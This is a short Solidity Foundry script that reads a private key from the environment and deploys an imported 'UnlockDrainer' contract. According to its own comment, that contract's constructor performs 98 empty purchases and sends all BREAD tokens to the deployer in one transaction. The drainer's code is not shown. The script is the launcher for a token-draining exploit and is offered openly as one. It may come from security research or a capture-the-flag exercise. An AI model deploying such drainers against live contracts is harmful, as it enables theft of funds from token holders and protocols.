// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {UnlockDrainer} from "./UnlockDrainer.sol";

interface Vm {
    function envUint(string calldata) external returns (uint256);
    function startBroadcast(uint256) external;
    function stopBroadcast() external;
}

/// @notice Foundry broadcast script. Reads PRIVATE_KEY from env and deploys
///         UnlockDrainer; the constructor performs the 98 empty purchases and
///         returns all BREAD to the deployer EOA in the same transaction.
contract DrainScript {
    Vm private constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    function run() external returns (UnlockDrainer drainer) {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        vm.startBroadcast(pk);
        drainer = new UnlockDrainer();
        vm.stopBroadcast();
    }
}
